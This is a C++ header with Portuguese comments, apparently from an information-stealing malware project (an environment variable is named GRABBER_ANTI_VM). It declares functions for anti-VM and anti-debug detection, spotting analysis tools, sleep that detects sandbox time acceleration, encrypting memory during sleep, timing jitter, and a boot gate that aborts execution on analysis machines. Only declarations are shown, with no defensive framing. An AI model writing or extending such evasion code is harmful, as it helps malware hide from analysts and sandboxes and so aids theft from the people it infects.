// language: C++, file: hardening.h
// Anti-VM, anti-debug, sono ofuscado e jitter. Tudo sem import suspeito.

#ifndef HARDENING_H
#define HARDENING_H

#include <cstdint>
#include <string>

// Quantos sinais independentes de analise foram vistos (0 = maquina limpa).
int analysis_signals();
bool looks_virtualized();
bool looks_debugged();
bool analysis_tool_running();

// Sono que passa por NtDelayExecution, em pedacos irregulares, validando o
// tempo real decorrido (pega sandbox que acelera sleep). Retorna false se
// detectou aceleracao.
bool sleep_masked(uint64_t milliseconds, bool alertable = false);

// Embaralha e ofusca um buffer durante o sono: cifra, dorme, decifra.
void mask_region(void* data, size_t size, uint64_t milliseconds);

// jitter(base, 25) -> base +- 25%
uint64_t jitter(uint64_t base_ms, int percent);

// Registra o estado no log de boot; retorna false quando a maquina parece
// analise o bastante para abortar.
bool hardening_boot_gate();

// Politica configuravel (default: ambos ligados). Tambem le
// GRABBER_ANTI_VM=0 / GRABBER_ANTI_DEBUG=0 do ambiente.
void hardening_set_policy(bool anti_vm, bool anti_debug);
bool hardening_anti_vm();
bool hardening_anti_debug();

#endif
